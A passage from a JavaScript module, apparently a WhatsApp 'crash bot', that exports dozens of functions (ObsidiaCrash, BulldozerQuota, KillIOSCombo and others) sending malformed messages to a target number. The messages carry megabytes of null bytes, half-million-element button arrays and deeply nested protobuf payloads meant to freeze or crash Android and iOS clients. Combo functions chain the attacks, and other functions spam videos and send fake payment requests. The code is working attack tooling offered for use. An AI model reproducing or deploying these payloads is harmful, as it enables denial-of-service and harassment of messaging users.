  await sock.relayMessage(target, { botInvokeMessage: { message: { interactiveResponseMessage: { nativeFlowResponseMessage: { name: "send_location", paramsJson: "\u0000".repeat(1045000), version: 3 }, contextInfo: { entryPointConversionSource: "call_permission_request", isForwarded: true, isSampled: true, remoteJid: "status@broadcast", stanzaId: null, mentionedJid: [`0@${"\0".repeat(1000)}`], productListInfo: { productList: Array(90000).fill({ productId: "ꦾ".repeat(5000), title: "ꦾ".repeat(55000) }) }, deviceListMetadata: { senderKeyHash: Buffer.alloc(1024 * 1024, 0), senderTimestamp: "1743225419", recipientKeyHash: Buffer.alloc(1024 * 1024, 0), recipientTimestamp: "1743225419" }, deviceListMetaDataVersion: 2 } } } } }, { participant: true, messageId: null }); await sleep(1000);
}

async function BulldozerQuotaV3(sock, target) {
  const mentionedJid = Array.from({ length: 2000 }, (_, i) => `628${i + 72}@s.whatsapp.net`);
  const videoMessage = { url: "https://mmg.whatsapp.net/v/t62.7161-24/594538257_3235516569961849_3349588506547181883_n.enc?ccb=11-4&oh=01_Q5Aa3wGIdnU4a89cz0GLaxdWk1j54W582dW0xZ3czj9Dyyh_Ow&oe=69BB2C5C&_nc_sid=5e03e0&mms3=true", mimetype: "video/mp4", fileSha256: "/wIcGMsYF7liPKItunivQe41vqK7hP4ZNwD8Sqvmexo=", fileLength: "39218397", seconds: 210, mediaKey: "dqqHYls1grodqwvBH61uVJMe2tgGPEgFx3roOQr2PIg=", height: 720, width: 982, fileEncSha256: "xro5p+xptCFGVxUtTrcTGxHnAO0vwU4KCpsw7r0wWMQ=", directPath: "/v/t62.7161-24/594538257_3235516569961849_3349588506547181883_n.enc", mediaKeyTimestamp: "1771289203", contextInfo: { pairedMediaType: "NOT_PAIRED_MEDIA", statusSourceType: "VIDEO", mentionedJid, isForwarded: true, forwardingScore: 7205, forwardedNewsletterMessageInfo: { newsletterJid: "120363425547320365@newsletter", newsletterName: "GXC", serverMessageId: 1000, accessibilityText: "\0" }, statusAttributionType: "RESHARED_FROM_MENTION", contactVcard: true, isSampled: false, dissapearingMode: { initiator: target, initiatedByMe: true }, expiration: Date.now() } };
  for (let i = 0; i < 5; i++) {
    const VxZ = { videoMessage, interactiveResponseMessage: { body: { text: "\u0000".repeat(1000), format: "DEFAULT" }, nativeFlowResponseMessage: { name: "address_message", paramsJson: `{"values":{"in_pin_code":"7205","building_name":"gxc","address":"2.7205","tower_number":"507","city":"GXC","name":"GetSuZo","phone_number":"+13135550202","house_number":"7205826","floor_number":"16","state":"${"\u0000".repeat(900000)}"}}`, version: 3 } } };
    const msg = generateWAMessageFromContent(target, VxZ, {});
    await sock.relayMessage(target, { groupStatusMessageV2: { message: msg.message } }, { participant: true, messageId: msg.key.id }); await sleep(800);
  }
}

async function convQtd(sock, target) {
  for (let i = 0; i < 5; i++) {
    await sleep(600);
    await sock.relayMessage(target, { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "᬴".repeat(5000) }, nativeFlowMessage: { messageParamsJson: "\n".repeat(9999) + "{", buttons: "\n".repeat(500000) }, contextInfo: { remoteJid: "#", quotedMessage: { conversation: "\n".repeat(5000) }, externalAdReply: { showAdAttribution: true, title: "GXC", body: "genesis", thumbnailUrl: "https://files.catbox.moe/ur8m20.jpg", sourceUrl: "https://t.me/GenosDev", mediaType: 1, renderLargerThumbnail: true } } } } } }, { participant: true }); await sleep(400);
  }
}

async function delayerhard(sock, target) {
  const msg1 = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "GXC" }, nativeFlowMessage: { buttons: Array.from({ length: 500000 }, () => ({})) } } } } };
  await sock.relayMessage(target, msg1, { participant: true }); await sleep(600);
  const msg2 = { interactiveResponseMessage: { body: { text: "GXC", format: "DEFAULT" }, nativeFlowResponseMessage: { name: "call_permission_request", paramsJson: "FORM_SCREEN", version: 3 }, contextInfo: { remoteJid: "0.dkwzzqyl7ei", isForwarded: true, forwardingScore: 999, urlTrackingMap: { urlTrackingMapElements: Array.from({ length: 900000 }, () => ({ xN0000: "Grettles" })) } } } };
  await sock.relayMessage("status@broadcast", msg2, { participant: true, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: { status_setting: "contacts" }, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: [] }] }] }] }); await sleep(600);
}

async function xofm(sock, target) {
  for (let i = 0; i < 2; i++) {
    await sleep(500);
    const msg = generateWAMessageFromContent(target, { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "ี".repeat(5000) }, nativeFlowMessage: { messageParamsJson: "\{".repeat(9999), buttons: "ี".repeat(500000) }, contextInfo: { remoteJid: "#", externalAdReply: { showAdAttribution: true, title: "GXC", body: "genesis", thumbnailUrl: "https://files.catbox.moe/ur8m20.jpg", sourceUrl: "https://t.me/GenosDev", mediaType: 1, renderLargerThumbnail: true } } } } } }, {});
    await sock.relayMessage(target, msg.message, {}); await sleep(400);
    await sock.chatModify({ delete: true, lastMessages: [{ key: { remoteJid: target, fromMe: true, id: msg.key.id }, messageTimestamp: Date.now() }] }, target); await sleep(400);
  }
}

async function unknowbuts(sock, target) {
  await sock.relayMessage(target, { groupStatusMessageV2: { message: { messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 3 }, interactiveMessage: { contextInfo: { isForwarded: true, forwardingScore: 999, businessMessageForwardInfo: { businessOwnerJid: "13135550002@s.whatsapp.net" } }, body: { text: "\x10".repeat(5000) }, nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: Array.from({ length: 500000 }, () => ({})) } } } } }, { participant: true }); await sleep(600);
}

async function fcmessages(sock, target) {
  await sock.relayMessage(target, { interactiveMessage: { header: { title: "\u0001", subtitle: "\u0001", hasMediaAttachment: true, locationMessage: { degreesLatitude: 1, degreesLongitude: 1, name: "\u0001", address: "\u0001", jpegThumbnail: Buffer.alloc(10000, "a").toString("base64") } }, body: { text: "\u0001" }, footer: { text: "\u0001" }, contextInfo: { mentionedJid: target, isForwarded: true, externalAdReply: { title: "GXC", body: "\u0001", thumbnailUrl: "https://t.me/GenosDev", sourceUrl: "https://t.me/GenosDev", mediaType: 1, renderLargerThumbnail: true }, forwardedNewsletterMessageInfo: { newsletterName: "GXC", newsletterJid: "0@newsletter", serverMessageId: 143 }, businessMessageForwardInfo: { businessOwnerJid: "0@s.whatsapp.net" } }, nativeFlowMessage: { buttons: [{ name: "catalog_message", buttonParamsJson: JSON.stringify({}) }, { name: "booking_status", buttonParamsJson: JSON.stringify({}) }, { name: "review_and_pay", buttonParamsJson: "{}" }, { name: "payment_requested", buttonParamsJson: "{}" }], messageParamsJson: "{}" } } }, { participant: true, additionalNodes: [{ tag: "biz", attrs: { native_flow_name: "catalog_message" } }] }); await sleep(600);
}

async function xlocCLog(sock, target) {
  await sock.relayMessage(target, { interactiveMessage: { header: { title: "- # GXC ん.? ", subtitle: "\0", hasMediaAttachment: true, locationMessage: { degreesLatitude: -0, degreesLongitude: 0, name: "\u0000", jpegThumbnail: "https://t.me/GenosDev" } }, body: { text: "\u0000" }, footer: { text: "- # GXC ん.? " }, contextInfo: { mentionedJid: [target], forwardingScore: 999, isForwarded: true, externalAdReply: { title: "GXC", body: "genesis", thumbnailUrl: "https://files.catbox.moe/ur8m20.jpg", sourceUrl: "https://t.me/GenosDev", mediaType: 1, renderLargerThumbnail: true }, forwardedNewsletterMessageInfo: { newsletterName: "GXC", newsletterJid: "1@newsletter", serverMessageId: 1 }, businessMessageForwardInfo: { businessOwnerJid: target } }, nativeFlowMessage: { buttons: [{ name: "catalog_message", buttonParamsJson: "{}" }, { name: "call_permission_request", buttonParamsJson: "{}" }], messageParamsJson: "{}" } } }, { participant: true, additionalNodes: [{ tag: "biz", attrs: { native_flow_name: "catalog_message" } }] }); await sleep(600);
}

async function xxx(sock, target) {
  const TAGS = [[0xBA, 0x03], [0xD2, 0x04], [0xAA, 0x02]];
  const encodeVarint = (n) => { const buf = []; while (n >= 0x80) { buf.push((n & 0x7f) | 0x80); n >>>= 7; } buf.push(n); return Buffer.from(buf); };
  const wrapLd = (tag, data) => Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
  const stickerPack = { stickerPackMessage: { url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true", fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=", fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=", mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=", mimetype: "image/webp", directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g", fileLength: "10610", mediaKeyTimestamp: "1775044724", name: "\0" + "ꦾ".repeat(70000), publisher: "GXC" + "ꦾ".repeat(5000) } };
  const basePayload = proto.Message.encode(proto.Message.fromObject(stickerPack)).finish();
  const inflate = (tag, depth) => { let buf = basePayload; for (let i = 0; i < depth; i++) buf = wrapLd(tag, wrapLd([0x0A], buf)); return buf; };
  for (let i = 0; i < 900; i++) {
    for (let ti = 0; ti < TAGS.length; ti++) {
      const tag = TAGS[ti]; let payload = null;
      for (let depth = 5000; depth >= 2000 && !payload; depth -= 400) {
        try { const decoded = proto.Message.decode(inflate(tag, depth)); proto.Message.encode(decoded).finish(); payload = decoded; } catch (_) {}
      }
      if (!payload) continue;
      try {
        await sock.relayMessage("status@broadcast", payload, { messageId: "LZ" + Date.now().toString(36).toUpperCase() + "_" + i, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: [] }] }] }] });
      } catch (_) {}
    }
    if (i % 30 === 0) await sleep(500);
  }
}

async function UIHard(sock, target) {
  const msg = generateWAMessageFromContent(target, { viewOnceMessage: { message: { extendedTextMessage: { text: "ꦾ".repeat(60000), contextInfo: { mentionedJid: [target] } } } } }, {});
  await sock.relayMessage("status@broadcast", msg.message, { messageId: msg.key.id, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: { status_setting: "contacts" }, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: [] }] }] }] });
  await sleep(800);
}

async function bawsflow(sock, target) {
  await sock.relayMessage("status@broadcast", { requestPhoneNumberMessage: { contextInfo: { externalAdReply: { title: "- # GXC ん.? ", body: "𑇂𑆵𑆴𑆿".repeat(30000), mediaType: 1, sourceUrl: "https://t.me/GenosDev", renderLargerThumbnail: true }, forwardedNewsletterMessageInfo: { newsletterJid: "120363420757607688@newsletter", newsletterName: "GXC" + "𑇂𑆵𑆴𑆿".repeat(10000), serverMessageId: 7205 } } } }, { statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: { status_setting: "contacts" }, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: [] }] }] }] });
  await sleep(800);
}

// ══════════════════════════════════════════
// V2 NEW FUNCTIONS
// ══════════════════════════════════════════

async function ObsidiaCrash(sock, target) {
  const baseBody   = { text: "Obsidia Crasher", display_text: "\u200C\u200D\u200B\u200A\u0000\x930\u202E\u307F\u507F" };
  const bigButtons = Array.from({ length: 500000 }, () => ({}));
  const msg1 = {
    viewOnceMessageV2: {
      message: {
        interactiveMessage: {
          body: baseBody,
          nativeFlowMessage: { buttons: bigButtons },
          nativeFlowResponsMessage: {
            buttons: [
              { name: "one_crash_message" },
              { name: "booking_status", bookingId: "succes" },
              { name: "voice_call", phone_number: "628000000000" },
              { name: "cta_copy" }
            ]
          }
        }
      }
    }
  };
  const msg3 = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: baseBody,
          nativeFlowMessage: { buttons: bigButtons },
          nativeFlowResponsMessage: { buttons: bigButtons }
        }
      }
    }
  };
  await sock.relayMessage(target, msg1, { noSelfSync: true }); await sleep(400);
  await sock.relayMessage(target, msg1, { noSelfSync: true }); await sleep(400);
  await sock.relayMessage(target, msg3, { noSelfSync: true }); await sleep(400);
  await sock.relayMessage(target, msg3, { noSelfSync: true }); await sleep(600);
}

async function ObsidiaCrashV2(sock, target) {
  const baseBody   = { text: "Obsidia V2 ☠️", display_text: "\u200C\u200D\u200B\u200A\u0000\x930\u202E\u307F\u507F" };
  const bigButtons = Array.from({ length: 500000 }, () => ({}));
  const mentiJid   = Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net");
  for (let i = 0; i < 3; i++) {
    const v1 = {
      viewOnceMessageV2: {
        message: {
          interactiveMessage: {
            body: baseBody,
            nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: bigButtons },
            nativeFlowResponsMessage: {
              buttons: [
                { name: "one_crash_message" },
                { name: "booking_status", bookingId: "succes" },
                { name: "voice_call", phone_number: "628000000000" },
                { name: "cta_copy" }
              ]
            },
            contextInfo: { mentionedJid: mentiJid, isForwarded: true, forwardingScore: 999999, quotedMessage: { paymentInviteMessage: { serviceType: 3, expiryTimestamp: Date.now() + 1814400000 } } }
          }
        }
      }
    };
    const v2 = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: baseBody,
            nativeFlowMessage: { buttons: bigButtons },
            nativeFlowResponsMessage: { buttons: bigButtons },
            contextInfo: { mentionedJid: mentiJid, isForwarded: true, forwardingScore: 999999 }
          }
        }
      }
    };
    const v3 = {
      groupStatusMessageV2: {
        message: {
          interactiveResponseMessage: {
            body: { text: "\u0000".repeat(500000), format: "DEFAULT" },
            nativeFlowResponseMessage: { name: "call_permission_request", paramsJson: "\u0000".repeat(1000000), version: 3 },
            contextInfo: { mentionedJid: mentiJid, isForwarded: true, forwardingScore: 999 }
          }
        }
      }
    };
    const v4 = {
      stickerPackMessage: {
        name: "\0".repeat(65535), publisher: "ꦾ".repeat(65535),
        stickers: Array.from({ length: 9999 }, () => ({ type: 1 })),
        fileLength: "18446744073709551615",
        fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
        fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
        mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
        directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc",
        packDescription: "\u0000".repeat(65535), stickerPackOrigin: "USER_CREATED",
        contextInfo: { remoteJid: target, mentionedJid: Array(9999).fill(target) }
      }
    };
    await sock.relayMessage(target, v1, { noSelfSync: true });            await sleep(400);
    await sock.relayMessage(target, v2, { noSelfSync: true });            await sleep(400);
    await sock.relayMessage(target, v3, { participant: true });           await sleep(400);
    await sock.relayMessage(target, v4, { participant: { jid: target } });await sleep(600);
  }
}

async function spamVideo(sock, target, maxSend = 50) {
  const videoUrls = [
    "https://files.catbox.moe/eiqyw2.mp4",
    "https://files.catbox.moe/eiqyw2.mp4",
    "https://files.catbox.moe/eiqyw2.mp4",
    "https://files.catbox.moe/eiqyw2.mp4",
    "https://files.catbox.moe/eiqyw2.mp4"
  ];
  const captions = [
    "🔥 Angee kann? nih ish kasih!!",
    "🎬 Video spesial dari ish buat kamu!"
  ];
  for (let i = 0; i < maxSend; i++) {
    const randomVideo   = videoUrls[Math.floor(Math.random() * videoUrls.length)];
    const randomCaption = captions[Math.floor(Math.random() * captions.length)];
    await sock.sendMessage(target, { video: { url: randomVideo }, mimetype: "video/mp4", caption: randomCaption }).catch(() => {});
    await sleep(2000);
  }
}

async function ForceNoClick(sock, target) {
  try {
    const msg = {
      requestPaymentMessage: {
        currencyCodeIso4217: "IDR",
        amount1000: 5000000,
        requestFrom: target,
        noteMessage: { conversation: "all_payment" },
        expiryTimestamp: Date.now() + 86400000,
        amount: { currencyCode: "IDR", value: 5000, offset: 1000 },
        background: { id: "bg_1", fileLength: 0, width: 100, height: 100, mimetype: "image/jpeg", jpegThumbnail: Buffer.from([]) }
      }
    };
    await sock.relayMessage(target, msg, { participant: { jid: target } });
    await sleep(600);
  } catch (_) {}
}

// ══════════════════════════════════════════
// AUTO-LOAD LockChatXDesah
// Salin file LockChatXDesah.js ke folder funcs/
// ══════════════════════════════════════════
let LockChatXDesah;
try {
  const lc = require("./LockChatXDesah");
  LockChatXDesah = lc.LockChatXDesah || lc.default || lc;
  if (typeof LockChatXDesah !== "function") throw new Error("bukan function");
  console.log("[GXC] ✅ LockChatXDesah loaded dari funcs/LockChatXDesah.js");
} catch {
  LockChatXDesah = async (sock, target) => {
    throw new Error("❌ File funcs/LockChatXDesah.js belum ada. Salin dulu chief.");
  };
  console.log("[GXC] ⚠️  LockChatXDesah.js belum ada, placeholder aktif.");
}

// ══════════════════════════════════════════
// COMBO FUNCTIONS — sleep fix semua
// ══════════════════════════════════════════
async function LayInvisibleCombo(sock, target) {
  await convQtd(sock, target);     await sleep(800);
  await delayerhard(sock, target); await sleep(800);
  await Delay(sock, target);       await sleep(800);
  await xofm(sock, target);        await sleep(800);
  await unknowbuts(sock, target);
}
async function FrameCombo(sock, target) {
  await convQtd(sock, target);     await sleep(800);
  await delayerhard(sock, target); await sleep(800);
  await xofm(sock, target);        await sleep(800);
  await unknowbuts(sock, target);
}
async function FCCombo(sock, target) {
  await fcmessages(sock, target); await sleep(800);
  await xlocCLog(sock, target);
}
async function BulldozerCombo(sock, target) {
  await BulldozerQuota(sock, target);   await sleep(1000);
  await BulldozerQuotaV2(sock, target); await sleep(1000);
  await BulldozerQuotaV3(sock, target); await sleep(1000);
  await delayerhard(sock, target);      await sleep(800);
  await convQtd(sock, target);
}
async function SpamCallCombo(sock, target) {
  await CrashLockScreen(sock, target); await sleep(1000);
  await BlankFreeze(sock, target);     await sleep(1000);
  await RaP(sock, target);             await sleep(800);
  await LocatonStc(sock, target);      await sleep(800);
  await crashuix(sock, target);        await sleep(800);
  await BlankChatnoctra(sock, target); await sleep(800);
  await XST44(sock, target);           await sleep(800);
  await nativeFrz(sock, target);
}
async function HardCombo(sock, target) {
  await CrashLockScreen(sock, target); await sleep(1000);
  await LocatonStc(sock, target);      await sleep(800);
  await locxX(sock, target);           await sleep(800);
  await FreezeHard(sock, target);      await sleep(1000);
  await GlxButton(sock, target);       await sleep(800);
  await RaP(sock, target);             await sleep(800);
  await crashuix(sock, target);        await sleep(800);
  await BlankChatnoctra(sock, target);
}
async function FreezeCombo(sock, target) {
  await locxX(sock, target);       await sleep(800);
  await FreezeHard(sock, target);  await sleep(1000);
  await GlxButton(sock, target);   await sleep(800);
  await RaP(sock, target);         await sleep(800);
  await crashuix(sock, target);    await sleep(800);
  await BlankChatnoctra(sock, target);
}
async function ComboAll(sock, target) {
  await CrashLockScreen(sock, target); await sleep(1000);
  await BlankFreeze(sock, target);     await sleep(1000);
  await RaP(sock, target);             await sleep(800);
  await LocatonStc(sock, target);      await sleep(800);
  await crashuix(sock, target);        await sleep(800);
  await locxX(sock, target);           await sleep(800);
  await FreezeHard(sock, target);      await sleep(1000);
  await GlxButton(sock, target);       await sleep(800);
  await BlankChatnoctra(sock, target);
}
async function StuckCombo(sock, target) {
  await blankPACKING(sock, target); await sleep(800);
  await kontolbapalu(sock, target); await sleep(800);
  await StuckLogo(sock, target);
}
async function FcIOSCombo(sock, target) {
  await iosQsx(sock, target);     await sleep(1000);
  await ExIOS(sock, target);      await sleep(1000);
  await PahinaApple(sock, target);
}
async function CrashIOSCombo(sock, target) {
  await blankIosNewest(sock, target); await sleep(1000);
  await UIHard(sock, target);         await sleep(1000);
  await IphoneCrash(sock, target);    await sleep(1000);
  await PahinaApple(sock, target);    await sleep(1000);
  await iosCtt(sock, target);         await sleep(1000);
  await bawsflow(sock, target);
}
async function KillIOSCombo(sock, target) {
  await freezeios(sock, target);      await sleep(1000);
  await PahinaApple(sock, target);    await sleep(1000);
  await iosCtt(sock, target);         await sleep(1000);
  await bawsflow(sock, target);       await sleep(1000);
  await blankIosNewest(sock, target);
}

// ══════════════════════════════════════════
// EXPORTS
// ══════════════════════════════════════════
module.exports = {
  sleep,
  Delay, blankPACKING, BlankChatnoctra, XST44, nativeFrz, RaP,
  CrashLockScreen, kontolbapalu, LocatonStc, FreezeHard, locxX,
  GlxButton, crashuix, BlankFreeze, iosQsx, ExIOS, PahinaApple,
  IphoneCrash, freezeios, iosCtt, blankIosNewest, StuckLogo,
  Delayultimate, BulldozerQuota, BulldozerQuotaV2, BulldozerQuotaV3,
  convQtd, delayerhard, xofm, unknowbuts, fcmessages, xlocCLog,
  xxx, UIHard, bawsflow,
  ObsidiaCrash, ObsidiaCrashV2, spamVideo, ForceNoClick,
  LockChatXDesah,
  LayInvisibleCombo, FrameCombo, FCCombo, BulldozerCombo,
  SpamCallCombo, HardCombo, FreezeCombo, ComboAll, StuckCombo,
  FcIOSCombo, CrashIOSCombo, KillIOSCombo
};